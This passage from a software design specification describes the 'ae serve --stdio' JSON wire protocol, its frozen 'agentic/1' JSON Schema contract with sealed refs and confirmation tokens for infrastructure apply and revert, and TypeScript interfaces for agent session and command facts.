    mods, Java Black Box, and Python `session-journey`, and it is how a surface other than the CLI
    drives plan/confirm/apply. Built in slice 2; the contract is §3.3.1.
  - Every `--json` response and every wire response carries `"schema": "agentic/1"`. The
    contract for Python, Java, Rust and shell callers is one JSON Schema file,
    `contract/agentic-1.schema.json`, printed by `ae schema` (§3.3.2). The TypeScript types in
    `@nathanmauro/agentlog-core` (`wire.ts`, `actions.ts`, `model.ts`) describe the same shapes and
    are held to the file by tests; the file, not the types, is what is published.

#### 3.3.1 The `ae serve --stdio` Wire (as built, slices 2, 3 and 5)

One JSON object per line in each direction, UTF-8, split on `0x0A`:

```text
-> {"id": 7, "method": "execute", "params": {"ref": {...}}}
<- {"schema": "agentic/1", "id": 7, "ok": true, "result": {"outcome": "refused", "reason": "needs_confirmation", "confirmToken": "...", "data": {...}}}
<- {"schema": "agentic/1", "id": 8, "ok": false, "error": {"code": "not_found", "phase": "failed", "message": "..."}}
<- {"schema": "agentic/1", "id": null, "ok": false, "error": {"code": "parse_error", "phase": "rejected", "message": "..."}}
```

- **The envelope is bespoke, not JSON-RPC, on purpose.** `ok: false` means the request has
  no result: the server did not start it or could not answer it. What the authority decides
  about an op is always a result. An `ExecuteResult`, refusals and failed applies included,
  travels as `ok: true`, and the result of `execute` is the `ExecuteResult` itself, with
  nothing wrapped around it. A client library that turns protocol errors into exceptions
  therefore cannot lose `needs_confirmation`, `plan_drifted` or a failed apply's receipt in a
  `catch`. A line carrying a `jsonrpc` key is refused, so nobody mistakes the one for the other.
- **Three rules a client can rely on.**
  1. Every request line the server reads that has a usable `id` (a string of 1 to 128 code
     points or an integer in the safe range, echoed with its type) gets exactly one response
     line carrying it, a result or an error. Ids are compared as JSON values: `7` and `7.0`
     are one id, `7` and `"7"` are two, and a server writes an integer id in digits only, so
     a client whose JSON library keeps `7.0` apart from `7` still finds its answer. An id may
     be used again once its response is written. A line whose id is still unanswered cannot
     be told from the request before it: it gets no response of its own and ends the
     connection (`duplicate_id`).
  2. A response with `id: null` is the last line the server writes, and it writes one only
     when it ends the connection over input it cannot attribute to a request: a line that is
     not a request, one with no usable id or with an id still unanswered, a line over the
     limit, or input that ends in the middle of a line. It is held back until every request
     before that has answered, and nothing after it is read, so a request with no answer by
     then never ran. A server that ends for any other reason (input that ends after a whole
     line, a signal) writes no such line and answers every request it read. Output that
     ends with a request unanswered and no `id: null` line means the server or the
     connection was cut off, and nothing is known about that request.
  3. `error.phase` says whether a failed request started, whatever its `code` is.
     `rejected`: nothing was read, run or changed (`bad_params`, `unknown_method`,
     `not_permitted`, `unsupported_schema`, `shutting_down`, and every `id: null` fault).
     `failed`: the server started it and could not answer (`not_found`, `unavailable`,
     `result_too_large`, `internal_error`). After `failed` on a mutating `execute`, read
     `infra.status` before sending it again: a mutating `execute` sent with `stateVersion` n
     claims sequence n + 1, so that is the sequence to look for. `phase` says what happened,
     not whether another try would work: `shutting_down` is `rejected` and would succeed on
     another server, `not_found` is `failed` and will fail again.
- **What a client branches on, and what it only displays.** `error.phase` and
  `result.outcome` (`done` | `refused` | `failed`) are closed and will never gain a value.
  `error.code` and `reason` explain them and may. A client written today therefore knows what
  to do with an error code or a refusal reason invented next year, and it shows the new
  one as it came: all three lists (error codes, refusal reasons, failure reasons) read an
  unknown value as itself, never as a stand-in that would hide what the server said. Two
  things would otherwise send a client to an open enum, and each has a rule instead: a
  refusal that carries `confirmToken` is a question (send the same ref again with the
  token), whatever its `reason`; and `outcome` says what happened, so a receipt `status`
  explains it and never overrides it.
- **The same ref plus the token is always the whole next request.** A token is issued only
  when that is true, so a client that follows the rule cannot loop and never has to know
  which op it is confirming. A revert is one ref sent twice with the token between: the
  token, not a second hash on the op, is what binds the second step to the plan shown. A
  refusal names that plan in `planHash`, and `plan_drifted` shows the plan as it is now and
  carries no token (its ref names the old plan, so the same ref would not do). A refusal
  whose plan was left out of an oversize line carries no token either: a plan nobody could
  read is not confirmed, and the largest plans are the ones most worth reading. A token is
  good once, for ten minutes, and until the stack is asked about again; one the authority
  does not accept counts as absent, so the answer is the question again with a new token.
- **Two doors left open, both shut to a client that does not ask.** A line without `ok` is
  not a response: a server writes one only on a connection whose client asked for it, by a
  means a later revision defines (progress, events). And a connection speaks `agentic/1`
  unless the first request on it is a `hello` that names another schema the server speaks,
  so one binary can carry a later contract; a `hello` naming one it does not speak is
  `unsupported_schema` and changes nothing. `Response` itself is a closed union: `ok` is true or false and both are taken.
- **Methods:** `hello`, `sessions`, `commands`, `explain`, `output`, `doctor`, `infra.status`
  and `execute`. The read methods share `packages/cli/src/queries.ts` with `ae <verb> --json`,
  so both print the same bodies: a `--json` document is the method's result with `schema`
  added, and `ae infra <verb> --json` prints the `ExecuteResult` that `execute` returns.
- **Requests are checked against the published schema, strictly.** The server has no second
  table of what a request may say. A missing or mistyped param, or anything the schema does
  not name at any depth of the request (a property on the ref, on its op, on its target), is
  `bad_params` with a JSON Pointer into the request line (`/params/ref/target/region`), and
  never reaches the authority. A ref that carries a `seal` is held to it before that, as it
  arrived (§3.3.2).
- **A request names no paths, and can name everything a response hands out.** A session is
  named by its uri (`agent://<harness>/<id>`, the whole name, so a second harness needs no
  new param), by id, or by an id prefix (`[A-Za-z0-9._-]`, no separators). They are tried in
  that order, and a prefix that matches several sessions is `not_found`. A subagent's session
  is named by its uri and by nothing else (`.../sub/<agentId>`, nested up to four deep), which
  is what a `BlobHandle` or a row of `commands{subagents: true}` carries. A command is a
  one-based index (text that is all digits is nothing else), `=` followed by an exact id,
  an id, or an id prefix. An index is the command's place among the commands of the session
  that ran it (`command.sessionUri`), every branch included and its subagents' left out, so
  it does not move when a list is filtered, widened or grows; a harness whose ids are all
  digits is why `=<id>` exists. `doctor` takes `recent: N` and not a file, and `ae infra
init`, which binds a stack to a spec directory, is not a method at all. Responses can still show one (a plan's
  `specPath`, a stack's `specRoot`): the parent is local and already trusted with them.
- **Mutation authority is fixed at spawn.** A server started without `--allow` carries reads
  and the read-only ops (`diff`, `infra_plan`, `infra_drift`). A mutating op runs only if the
  parent named it (`--allow infra_apply,infra_revert`); otherwise `execute` answers
  `not_permitted`. No message changes the set, there is no wildcard, and `hello` reports it. An
  op this build does not know is `bad_params` and never reaches the authority. `--allow` only
  opens the door: every gate of §3.6.1 still runs behind it.
- **`--grease[=N]` makes the server behave like next year's.** Every object whose
  properties the schema lists gains one property named `x-grease-<hex>` in a response, at a
  position that changes from line to line and with a value of any JSON type, nested ones
  included. A client that reads tolerantly cannot tell; one that closes its objects, or
  matches a line by its first bytes, fails on the first response. Maps and free-form
  objects are left alone (a key there is data, and a greased counter would be a made-up
  count). A ref is greased like anything else and then sealed again over the grease, so a
  client that decodes a ref into the fields it knows and encodes it again is answered
  `bad_params`: the one mistake a tolerant reader makes easy is the one grease now catches.
  When a ref comes back the seal is checked first, as it arrived; then the server takes its
  own grease off `params.ref` before the strict check and relaxes nothing else. No name and
  no value in the contract starts with `x-grease-`, and the linter keeps it so. A list of actions also gains one that cannot be taken, with a grease id and effect
  kind: an action is an offer, so one more that nobody can accept says nothing false, and
  it trips a client that reads a list by position or switches on effect kind without a
  default. Both replayers drop those members before anything else, because a recorded
  conversation points into lists by position. An invented value anywhere else would be a
  lie about what happened, and the golden vectors cover unknown enum values and union
  members. `N` seeds what is added; without it
  the seed is random and printed to stderr.
- **Every string on the wire is well-formed Unicode.** A transcript can hold half a
  surrogate pair (a tool cut its output by code unit). Written out as it is, Rust's
  `serde_json` rejects the whole line and Go rewrites it, so the server replaces a lone
  surrogate with U+FFFD as it encodes (`encodeWireJson`), one unit for one unit, on the wire
  and in `--json` documents; a preview is never cut inside a pair, and a `...Units` count is
  of the text as sent.
- **Limits** (reported by `hello`): request lines up to 1 MiB, 64 requests accepted and not yet
  answered, response lines up to 8 MiB, each counted without its line feed. A larger read
  result is `result_too_large`, naming `limit` (or `recent`) where the method has one. An
  `execute` result must always arrive, so one that is too large is sent without its `data`
  and with `dataOmitted: true`, and if that is still too large, without its `actions` as
  well: a plan and what a stack offers can be read again, the receipt cannot. A confirm
  token stays behind with the plan it asks about. `infra.status` must always arrive too,
  since every recovery path starts there and a ledger only grows: it sheds the `changes` of
  every sequence but the latest, then the older sequences (the first `seq` is then above
  1), and last the `changes` of the latest. When 64 requests are in flight, or 8 MiB of
  responses are unwritten, the server stops reading. It never drops a request or a response.
- **Framing.** Lines are UTF-8 with no byte order mark and end in one line feed. A carriage
  return before it is white space, a blank line is skipped, and a line that holds a JSON
  object with a usable id is a request: whatever else is wrong with it (`"method": 42`) is
  an error for that id and the connection goes on. Anything else ends it.
- **Order.** Requests are dispatched in arrival order. Reads answer in that order; `execute`
  is asynchronous, so its answer can arrive after later reads. Match by `id`. Two requests in
  flight under one `id` end the connection (`duplicate_id`); an id whose answer has been
  written is free again.
- **A line the server cannot attribute to a request ends the connection:** bytes that are not
  UTF-8 JSON, an unusable `id`, a line over the limit, input that ends mid-line, a duplicate
  `id`. The server writes one `id: null` response, after the answers to everything it had
  started, and exits 65. Requests that arrived whole before the bad line still run, in order.

**Stopping.** "Dies with its parent" means: it accepts nothing more, and exits once every
apply it claimed has an outcome in the ledger. It never abandons a claimed apply to exit sooner
(§3.6.1, the claim is the point of no return).

| The parent...                                    | Request not started      | Started, nothing claimed | Claimed apply                                                                    | Exit     |
| :----------------------------------------------- | :----------------------- | :----------------------- | :------------------------------------------------------------------------------- | :------- |
| closes the server's stdin (end of input)         | runs                     | runs                     | runs to its outcome                                                              | 0        |
| sends SIGTERM, SIGINT or SIGHUP                  | answered `shutting_down` | refused `cancelled`      | runs to its outcome and is answered                                              | 128 + n  |
| sends a second signal                            |                          |                          | provider asked to stop at a safe point; `failed` + receipt, ledger `interrupted` | 128 + n  |
| stops reading, or closes the server's stdout     | never runs               | refused `cancelled`      | runs to its outcome; the ledger is the answer                                    | 74       |
| dies with the pipes held open by another process | never runs               | refused `cancelled`      | runs to its outcome (a 1s parent-pid watchdog notices)                           | 74       |
| sends a line that is not the protocol            | lines after it: not read | refused `cancelled`      | runs to its outcome                                                              | 65       |
| (server bug: uncaught exception)                 | answered `shutting_down` | refused `cancelled`      | runs to its outcome                                                              | 70       |
| SIGKILLs the server                              |                          |                          | the provider finishes alone; the stack is owned until it exits, then `in_doubt`  | (killed) |

#### 3.3.2 The Published Contract (`contract/agentic-1.schema.json`, slices 3 and 5)

`agentic/1` is one hand-kept JSON Schema file (draft 2020-12, 120 definitions). It is the
source: the build embeds it byte for byte (`scripts/gen-contract.mjs` writes
`packages/core/src/contract/schema.gen.ts`, and `--check` fails when that is stale), so the
bytes `ae schema` prints, the schema the server checks requests against and the digest `hello`
reports are one thing.

- **Why hand-kept, not generated from the TypeScript.** A generator publishes whatever the
  types happen to say, including accidents. The file is written for a reader who will never
  see the TypeScript, and the code is held to it: every line the server writes in the test
  suite, every `--json` document and every `ExecuteResult` the authority returns is validated
  against it, strictly.
- **A keyword profile small enough to implement anywhere.** `type`, `properties`, `required`,
  `additionalProperties`, `items`, `const`, `enum`, `oneOf`, `$ref`, `pattern`, `minLength`,
  `maxLength`, `minimum`, `maximum`, and `description`, which a validator skips and the
  freeze does not. No `allOf`, `anyOf`, `if`, `not` or `format`. Lengths the contract reports
  about text (`...Units`) are UTF-16 code units, the unit previews are cut in, and are sizes
  to show and compare, never offsets. A validator for it is under 400 lines
  (`packages/core/src/contract/validate.ts`; the Python one is about 150); a linter
  (`lint.ts`) holds the file to the profile, and each rule exists for a reason another
  language would otherwise trip on:
  - every `oneOf` of objects names its discriminator (`x-agentic-discriminator`) and each
    member pins it with a `const` no sibling repeats, so a union is a `match`, a sealed
    interface or a tagged enum, never a guess from which properties are present;
  - a property is optional or nullable, never both;
  - every integer states bounds inside the IEEE 754 safe range;
  - string lengths count code points, and patterns are anchored and avoid the constructs
    that differ between ECMAScript, Python `re`, Java and RE2;
  - a stability mark sits on a definition and nowhere else: one on a property could never
    be dropped, and its insides would have been compared all along;
  - no name and no value starts with `x-grease-`;
  - every definition is described and reachable from a method, a document or a root.
- **Requests closed, responses open.** A server validates a request strictly: an unknown
  property, enum value or union member anywhere in it is `bad_params`. A client reads a
  response tolerantly: it ignores properties it does not know, reads an unknown value of an
  open enum (`x-agentic-known`) as the schema says to (`x-agentic-unknown`: a known value to
  stand in for it, or `null` to carry the string as it came), and treats a union member
  with an unknown discriminator as one it cannot act on. A stand-in is used only where it
  errs toward caution (`stateLabel` reads as `unresolved`, a plan's `fidelity` as `glance`).
  A refusal reason, an error code and a failure reason are carried: read as `unsupported`,
  a refusal invented next year would hide an action for good. `enum` is used
  only where the list can never grow, and `x-agentic-closed` says why. The same mark on a
  union closes it: `ExecuteResult` carries it, so an outcome the schema lacks is not a result
  for any reader, exactly as an unknown `error.phase` is not an error.
- **Machine-readable tables in `x-agentic`:** `methods` (params and result definition per
  method), `documents` (the definition each `ae <verb> --json` prints), `ops` (action id,
  mutating or not, and the kind of `data` per op), `roots`, and the rules above as prose. The
  `ops` table is checked against `OP_TABLE` in `actions.ts`, the one place the code decides
  what an op is. A row of an op nothing implements carries `"stability": "experimental"`,
  like its definition, and is as unpromised: `diff` is not frozen at "returns no data".
- **Identity.** `ae schema` prints the file; `ae schema --digest` prints
  `sha256:<hex of the file's bytes>`; `ae schema --revision` prints its revision.
  `hello.contract` carries `{id, revision, digest}`, so a client pins the digest it was
  written against and knows at connect time whether the server speaks exactly that or
  something newer. The digest is of bytes and the gate compares bytes: a schema that claims
  a frozen revision must be that file exactly (`sameRevisionIssues`), so a reordered key or
  a converted line ending is a new revision, not a foreign digest under an old number.
  `.gitattributes` marks `contract/**` as `-text` so a checkout cannot convert it.
- **Frozen at revision 1 (slice 3d).** `contract/frozen/agentic-1.r1.schema.json` is the file
  as frozen, byte for byte. From here the schema changes only by addition, each change bumps
  the revision, and one revision has one digest: a schema that differs from the frozen file
  of its own revision fails the build's tests. `compatIssues(frozen, current)`
  (`contract/compat.ts`) is what "addition" means. Allowed: a new definition, a new optional
  property, a new value of an open enum, a new member of an open union, a new method,
  document or op, a new rule. Not allowed: removing or renaming anything; changing a type,
  const, closed enum, closed union, bound, length, pattern, discriminator, unknown-value
  reading or description; making a property required or no longer required; opening or
  closing an object. The gate is an allow-list: it compares every key of every node, so a
  keyword it has no rule for (`minItems`, `format`, `allOf`) is a change and not a blind
  spot. Key order is not content to the gate (two nodes that differ only in it compare
  equal, so a reordered row is not reported as a break), but it is to the digest, so a file
  that differs at all from a frozen one must carry a higher revision.
  The gate also compares what is outside the definitions: the file's own title and
  description, any key at the root or in `x-agentic` it has no rule for, and the place of
  every rule and profile line (a rule is cited by its number, so one may be added at the
  end and none moved). Its canonical form has no prototype, so a key named `__proto__`
  cannot vanish from a comparison. For a night there was a revision 2 (the actions, the
  plan hash on a refusal and a plan of an earlier revision, slice 5). Nothing had been
  published, so the third outside read folded it back: revision 1 is the file as it
  stands, and the first change after publication will be the first real revision 2.
- **A description is frozen like any other key.** Descriptions are where the contract says
  "oldest first", "tried in that order", "a replace counts as one add and one destroy", and
  a gate that let them be reworded let those flip with a revision bump. Sorting sentences
  into normative and explanatory would need a judgement nobody can check, so there is none:
  every description is part of the promise (the profile says so), none is ever reworded,
  and what only explains lives in `contract/README.md`, which may change. The price is that
  a typo in a description is permanent.
- **Why both directions.** Constraints are frozen in both directions on purpose:
  loosening one breaks the peer that validates, tightening one breaks the peer that writes,
  and which is which depends on whether the shape sits in a request or a response. A rule
  that needs no such bookkeeping is one nobody gets wrong.
- **What the freeze does not cover.** A definition marked `x-agentic-stability:
experimental` (16 of 120: the session ops, slots, fork and continuation lineage, the
  approval phase, the send receipt) is a shape that may still change. It may not vanish,
  and is frozen from the revision that drops the mark. `ae` produces none of them; the
  contract does not say no server does, or one could never be tried out before it is frozen. `unstable` (`Diagnostics`) is the same
  for good, and it is produced today. The coverage gate below is what keeps the mark
  honest, in both directions: a stable shape must be produced by real code, and an
  experimental one must never be written by a server or by `ae --json`. The second half
  found one the first time it ran: a subagent's lineage was marked experimental and served
  on every subagent session, with a made-up parent item. It is stable now, with the parent
  left out when it is not known (§7.4). An unpromised shape can sit inside a promised response (`diagnostics` is required
  in `commands` and in every file `doctor` reports, and `lineage` is a union with
  experimental members), so the profile says what a reader does with
  one, and that much is frozen: it checks the value for its JSON type and, in a union, its
  discriminator, may show it, and never acts on what is inside. The validator and the
  reader in both languages do exactly that, and the gate pins the JSON type of every
  unpromised definition and the discriminator value of every unpromised member of a
  promised union, or a changed one would start matching as a stable sibling or fail a
  client that validates as the README tells it to. A client never writes one; inside a ref
  a server issued it goes back with the ref, untouched.
- **A ref a server issued goes back verbatim.** A client sends back exactly the `ActionRef`
  an action carried, adding only `confirmToken`. It never rebuilds one from parts it
  understood, and it never runs the tolerant reader over one: a ref with what a newer server
  added taken off is a different request, and the strict server would accept it and act on
  the default. `ActionRef` is marked `x-agentic-verbatim`, and both readers (TypeScript and
  Python) leave such a value whole and check it for its JSON type only. Verbatim means the
  JSON value a parser yields: key order, white space and how a number or a string is
  spelled are not part of it, everything else is.
- **And the server can tell when one did not.** Advice does not survive a client that
  decodes into structs, the default in Go, Rust and Java: what it sends back is a
  well-formed ref with the newer property gone, and nothing distinguishes it from a ref the
  client wrote. So an issued ref carries a `seal` (`authority/seal.ts`): a digest of the
  canonical JSON of everything in the ref but the seal and `confirmToken`. The surface
  checks it on the ref as it arrived, before validation, and a ref that came back as
  something else is `bad_params` and never reaches a gate. A seal the server could not have
  made is refused the same way. It had to be in revision 1: a detection field added later
  would be stripped by the very clients it is meant to catch. The seal is unkeyed on
  purpose. It is not a secret and not authority: a client may write an unsealed ref for
  anything, and every ref meets every gate, so forging a seal buys nothing that leaving it
  off does not. What it catches is stripping, and a keyed seal would only add a secret to
  manage and a reason to believe a sealed ref deserves more trust. Its scope is stated: a
  sealed ref is good on the connection that issued it, a server may take it for longer
  (`ae` does, since the digest has no key), and a seal a server does not know is
  `bad_params` with one remedy, read again.
- **What the seal cannot catch, a rule does.** The likeliest lossy client drops the seal
  with everything else it has no field for, and what is left is a legal client-written
  ref. So the contract promises that no revision adds to a ref a property that narrows
  what the ref without it asks for: a narrower request is a new op or a new kind of
  target, and a ref with one of those cannot be cut down into a valid request for more. A
  greased server goes further and remembers the refs it issued (`serve.ts`, the last 4096),
  so one that comes back with seal and grease both gone is `bad_params` in a client's own
  test run.
- **The server issues the refs (slice 5).** `infra.status` and every `done` or
  `refused` result of `execute` carry optional `actions`: what the server offers next for
  the stack, each an `ActionDescriptor` whose `invoke` effect holds the ref to send back.
  After a plan or a drift check that found changes, the apply among them names exactly that
  plan; after a refusal that shows a plan, the apply names the plan shown and the revert
  is the same ref that was refused, and either is the ref the token goes on. After a plan
  of an earlier revision's spec (`infra_plan` with `targetRevision`), what is offered is
  the revert to it, since that spec is not in the working tree and an apply could not name
  it. Every issued ref is sealed. An apply is offered only for a plan that changes something
  and was made at the state the ledger is in; a revert goes to the last revision that
  applied before the current one (`revertTargetOf`); an op the server was not spawned to
  carry is listed with `availability: { ok: false, reason: 'unsupported' }`, and a mutating
  one is `owned_elsewhere` while another writer holds the stack. No issued ref carries
  `confirmToken`: adding it is the confirmation. A `failed` result carries none, so the
  ledger is asked (`infra.status`). The actions are advice, resolved by pure functions in
  core (`resolveStackActions`) and attached by the surface (`withNextActions`,
  `stackStatusResult` in `@nathanmauro/agentlog-node`); every ref goes through every gate when it
  comes back. `ae infra ... --json` prints the same documents, so each action's `cliArgv`
  is the next command line for a surface that can only spawn.
- **A client may still write a ref for a stack it names itself.** `target` and `op` are the
  whole of it, a mutating op on a stack also carries the `stateVersion` the client last
  read, and it has no seal. Without the version the op is refused `stale_state`: saying
  nothing is not saying "latest". The promise is scoped to stacks because that is where a
  version exists: no session shape exposes one yet, and a rule that every mutating op
  carries it would have made `send` unanswerable. A client never writes a ref from the
  parts of one it was issued, not even after `stale_state`: it reads `infra.status` and
  takes the ref offered there. `actionId`, `subject` and `argsHash` are display fields of a
  server-issued ref and optional.
- **The tolerant reader is a function, not advice.** `readContract(def, value)`
  (`contract/read.ts`) is what "responses are open" means: it drops properties the schema
  does not name, reads an unknown value of an open enum as its `x-agentic-unknown` or
  carries it when that is `null`, and cuts a union member down to its discriminator when
  the discriminator is unknown or the member is unpromised. What comes out is a value this
  build fully knows, except a carried string, an unpromised value that is not a union
  member (`Diagnostics`: whole, to show) and a verbatim value, which it does not touch.
  `forDisplay` reads a copy of a ref like anything else, to show or compare, never to send.

**The kit (`contract/`, slice 3c).** What somebody writing a client in another language is
handed, and nothing in it depends on the TypeScript (`contract/README.md` is its front door):

- **Golden vectors.** `vectors/validate.json`: values, and whether a tolerant client and a
  strict server accept them, with the JSON Pointer of the issue. The cases a second
  implementation gets wrong are there on purpose: a boolean is not an integer, `1.0` and
  `1e2` are, length counts code points, `$` is the end of the string and not the place before
  a final newline, a pointer escapes `/` and `~`. `vectors/read.json`: values from a newer
  server, and what a client of this schema reads from them. 155 cases in all, among them a
  sealed ref, nested subagent uris, a fragment kind nobody has defined, `=<id>`, null
  counts, an unknown refusal carried as it came, and an unpromised member checked for its
  type only.
- **Transcripts.** `transcripts/*.ndjson`: ten conversations recorded from the real binary
  by `scripts/transcripts.mjs record`, never written by hand. Reads, errors that keep the
  connection, each fault that ends it (exit 65, `id: null` last), a read-only server, and
  the infra lifecycle on real Terraform, driven through the refs the server issues: plan,
  apply refused without the token, apply, the same ref refused as stale, drift, an edit to
  the spec, apply, a plan of the revision a revert would go to, and the revert as one ref
  sent twice with the token between; an issued ref with its op swapped under the seal and
  a seal a client made up, both `bad_params`; a subagent's session by uri, an index inside
  it and `=<id>`; and an apply that Terraform fails, by a client that writes its own refs.
  A step is a
  line sent, a line expected (with the JSON Pointers that differ between runs listed, and
  the ones a later request needs captured), a file written, end of input, or the exit code.
- **A second-language client.** `kit/replay.py`, Python standard library only, about 800
  lines with its own validator and reader. It reads the schema file, the vectors and the
  transcripts and nothing else, drives the real binary through every transcript, and checks
  that `hello.contract` names the file it was given. It is run by the test suite, plain and
  against a greased server, so it stays true. Against a greased server it compares as a
  client reads and takes the seals off the copies it compares, since a greased server seals
  over its grease; what it sends back is the ref as it arrived.

### 3.4 Exact TypeScript Interfaces

#### A. Core Facts (`@nathanmauro/agentlog-core` — `model.ts` & `fold/events.ts`)

```ts
export const SCHEMA_VERSION = 'agentic/1' as const;

// Harness = who authors the transcript (never 'herdr', 'pty', or 't3')
export type Harness = 'claude' | 'codex' | 'antigravity';

export type SessionUri = string & { readonly __brand: 'SessionUri' };
export type SlotUri = string & { readonly __brand: 'SlotUri' };

export interface ItemRef {
  session: SessionUri;
  turnId: string;
  itemId: string;
}

export type Liveness = 'active' | 'abandoned';
export type Evidence = 'native' | 'hook' | 'lsof' | 'argv' | 'parsed' | 'inferred';

export type Lineage =
  | { kind: 'root' }
  // `parent`: the item that started it, absent when no transcript read so far says which.
  | { kind: 'subagent'; agentId: string; parent?: ItemRef }
  | { kind: 'fork'; of: SessionUri; inheritedThroughItemId?: string }
  | {
      kind: 'continuation';
      of: SessionUri;
      cause: 'clear' | 'resume' | 'handoff';
      evidence: Evidence;
    };

// Wire-safe opaque handle — NEVER carries raw filesystem paths (C1)
export type BlobPart = 'stdout' | 'stderr' | 'merged' | 'diff' | 'image' | 'raw';
export interface BlobHandle {
  sessionUri: SessionUri;
  itemId: string;
  part: BlobPart;
}

export type CommandPhase =
  | { phase: 'awaiting_approval' }
  | { phase: 'running'; background: boolean }
  | {
      phase: 'settled';
      outcome: 'ok' | 'failed' | 'denied' | 'interrupted';
      exitCode: number | null;
      exitEvidence: 'native' | 'parsed' | 'none';
      background: boolean;
    }
  | { phase: 'unresolved' }; // later turn opened or session ended with no result

export interface OutputFact {
  streams: 'split' | 'merged';
  source: 'transcript' | 'hook_clipped';
  sourceComplete: boolean; // false = harness/hook clipped & no spillover file
  stdoutUnits?: number; // UTF-16 code units (language-only ES2023)
  stderrUnits?: number;
  mergedUnits?: number;
  hasAnsi?: boolean;
  hasSpillover?: boolean;
  emptyExpected?: boolean;
  handle?: BlobHandle;
}

export interface CommandFact {
  kind: 'command';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  durationMs: number | null;
  raw: { argv?: string[]; shell?: string }; // verbatim harness payload
  command: string; // wrapper (e.g. zsh -lc) unwrapped
  cwd: string | null; // normalized POSIX path
  explicitDescription?: string; // Claude Bash.description / Agy toolSummary
  commentaryItemId?: string; // set ONLY if exactly 1 command follows it
  state: CommandPhase;
  output: OutputFact;
  note?: string;
}

// Deduplicated ToolKind (removed execute, agent, ask — each has its own TurnItemFact)
export type ToolKind =
  'read' | 'edit' | 'delete' | 'move' | 'search' | 'think' | 'fetch' | 'mcp' | 'other';

export interface FileLocation {
  path: string;
  line?: number;
  endLine?: number;
}

export interface InfraPlanChange {
  address: string;
  action: 'create' | 'update' | 'delete' | 'replace' | 'adopt';
  summary?: string; // names what changes, never a value
}

export interface InfraPlanArtifact {
  kind: 'infra_plan';
  id: string;
  producedBy?: ItemRef; // absent when `ae infra plan` made it, not a transcript item
  fidelity: 'exact' | 'glance';
  provider: 'opentofu' | 'terraform' | 'cockpit-svc' | string;
  stack: string;
  specPath: string; // display only; the authority resolves the spec root from its registry
  planHash: string; // bound into the infra_apply op to reject stale/drifted plans
  stateVersion: number; // ledger sequence of the stack when planned; apply binds it too
  summary: { add: number; change: number; destroy: number };
  changes: InfraPlanChange[];
  reversible: boolean; // spec-reversible: a prior revision exists and nothing is deleted
  irreversible: string[]; // addresses whose delete/replace makes it not reversible
}

export type Artifact =
  | {
      kind: 'file_change';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      path: string;
      changeKind: 'create' | 'modify' | 'delete' | 'rename';
      oldPath?: string;
      unifiedDiff?: string;
      diffHandle?: BlobHandle;
    }
  | {
      kind: 'file_touch';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      location: FileLocation;
      access: 'read' | 'search' | 'mention';
    }
  | {
      kind: 'image';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      mimeType: string;
      caption?: string;
      handle: BlobHandle;
    }
  | InfraPlanArtifact;

export interface ToolCallFact {
  kind: 'tool_call';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  durationMs: number | null;
  toolName: string;
  toolKind: ToolKind;
  title: string;
  locations: FileLocation[];
  state: CommandPhase;
  output: OutputFact;
  artifacts?: Artifact[];
}

export interface AssistantMessageFact {
  kind: 'assistant_message';
  ref: ItemRef; // itemId = `<message.id>#<blockIndex>`
  liveness: Liveness;
  atMs: number;
  text: string;
  phase: 'final_answer' | 'commentary' | 'away_summary' | 'unknown';
}

export interface ReasoningFact {
  kind: 'reasoning';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  summary?: string;
  durationMs?: number;
}

export interface ApprovalFact {
  kind: 'approval';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  promptKind: 'permission' | 'question' | 'auth';
  question: string;
  promptHash: string;
  options?: Array<{ id: string; label: string; risky?: boolean }>;
  resolution?: 'allow_once' | 'allow_always' | 'reject_once' | 'reject_always' | 'answered';
}

export interface SubagentFact {
  kind: 'subagent';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  childSessionUri?: SessionUri;
  role?: string;
  description: string;
  state: CommandPhase;
}

export interface CompactionFact {
  kind: 'compaction';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  logicalParentId?: string;
  preTokens?: number;
}

export type TurnItemFact =
  | CommandFact
  | ToolCallFact
  | AssistantMessageFact
  | ReasoningFact
  | ApprovalFact
  | SubagentFact
  | CompactionFact;

// As built. A count is null when the harness does not report it, which is not zero: a
// harness without cache accounting must not read as "measured, none".
export interface TokenUsage {
  inputTokens: number | null;
  outputTokens: number | null;
  cacheReadTokens: number | null;
  cacheWriteTokens: number | null;
  reasoningTokens?: number;
  costUsd?: number;
  model?: string;
  messageId?: string; // exposed for cross-file fork deduplication (H6)
}

export interface TurnFact {
  id: string; // native opening prompt UUID (non-positional, M4)
  session: SessionUri;
  ordinal: number; // display ordinal, recomputed on projection
  liveness: Liveness;
  status: 'in_progress' | 'completed' | 'aborted' | 'interrupted' | 'error';
  startedAtMs?: number;
  endedAtMs?: number;
  prompt?: {
    text: string;
    source: 'typed' | 'queued' | 'suggestion' | 'voice' | 'unknown';
  };
  itemIds: string[];
  finalAnswerItemId?: string;
  usage?: TokenUsage;
}

// As built, and as published.
export interface SessionFact {
  uri: SessionUri; // compare it or send it back; never build one from `nativeId`
  harness: Harness;
  nativeId: string; // the harness's id for this session; a subagent's is its own agent id
  title: {
    text: string;
    source: 'custom' | 'agent_name' | 'ai' | 'first_prompt' | 'last_prompt' | 'fallback';
  };
  cwd: string | null;
  gitBranch?: string;
  version?: string;
  lineage: Lineage;
  startedAtMs: number | null;
  lastActivityAtMs: number | null; // last conversation row timestamp, NEVER stat.mtime
  usage?: TokenUsage; // absent when the harness reports no usage at all
  turnCount: number;
  activeTurnCount: number;
}

export interface Clock {
  ms: number;
  evidence: 'hook' | 'transcript' | 'observed';
  errorMs: number;
}

export type Attention =
  | { state: 'working' | 'idle' | 'done' | 'error' | 'ended'; since: Clock; turnCount: number }
  | {
      state: 'blocked';
      since: Clock;
      turnCount: number;
      kind: 'permission' | 'question' | 'auth';
      prompt?: string;
      approvalItemId?: string;
    };

export interface Binding {
  slot: SlotUri;
  session: SessionUri;
  epoch: number; // monotonic per-slot rebind counter
  fromMs: number;
  toMs?: number;
  evidence: Evidence;
}

export interface FoldDiagnostics {
  lines: number;
  consumed: number;
  ignoredKnown: number;
  unknown: number;
  malformed: number;
